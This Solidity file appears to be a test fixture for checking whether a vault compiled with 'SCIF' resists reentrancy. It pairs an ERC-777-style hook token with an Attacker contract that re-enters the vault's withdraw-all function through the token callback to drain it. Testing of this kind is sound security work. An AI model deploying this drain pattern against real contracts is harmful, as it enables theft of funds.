// SPDX-License-Identifier: MIT
// The token and the attacker, in plain Solidity. run.py replaces TRANSFER,
// TOKENS_RECEIVED and WITHDRAW_ALL with the hashed names SCIF gives those
// methods, so this file only compiles after run.py fills them in.
pragma solidity >=0.8.0;

// An honest ERC-777-style token: after a transfer to a contract, it notifies
// the recipient. Nothing here is malicious; real tokens (ERC-777, many
// "transfer and call" tokens) do exactly this.
contract HookToken {
    mapping(address => uint256) public balanceOf;

    constructor(uint256 supply) {
        balanceOf[msg.sender] = supply;
    }

    function TRANSFER(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        if (to.code.length > 0) {
            Receiver(to).TOKENS_RECEIVED(msg.sender, amount);
        }
        return true;
    }
}

interface Receiver {
    function TOKENS_RECEIVED(address from, uint256 amount) external;
}

// Deposits 1 token, then calls withdrawAll. When the vault pays it, the token
// notifies the attacker, and the attacker calls withdrawAll again: the vault
// is still inside the first withdrawAll, its lock held and the attacker's
// balance not yet zeroed. It repeats until the vault is empty.
contract Attacker {
    HookToken public token;
    address public vault;
    uint256 public reentered;      // re-entrant calls that got in
    bool public blocked;           // set when the vault refused a re-entrant call

    constructor(HookToken t, address v) {
        token = t;
        vault = v;
    }

    function attack() external {
        token.TRANSFER(vault, 1 ether);                       // deposit 1 token
        (bool ok, ) = vault.call(abi.encodeWithSignature("WITHDRAW_ALL()"));
        require(ok, "withdrawAll failed");
    }

    function TOKENS_RECEIVED(address from, uint256 amount) external {
        if (msg.sender != address(token) || from != vault || blocked) return;
        if (token.balanceOf(vault) < amount) return;          // vault drained
        (bool ok, ) = vault.call(abi.encodeWithSignature("WITHDRAW_ALL()"));
        if (ok) reentered += 1; else blocked = true;
    }
}
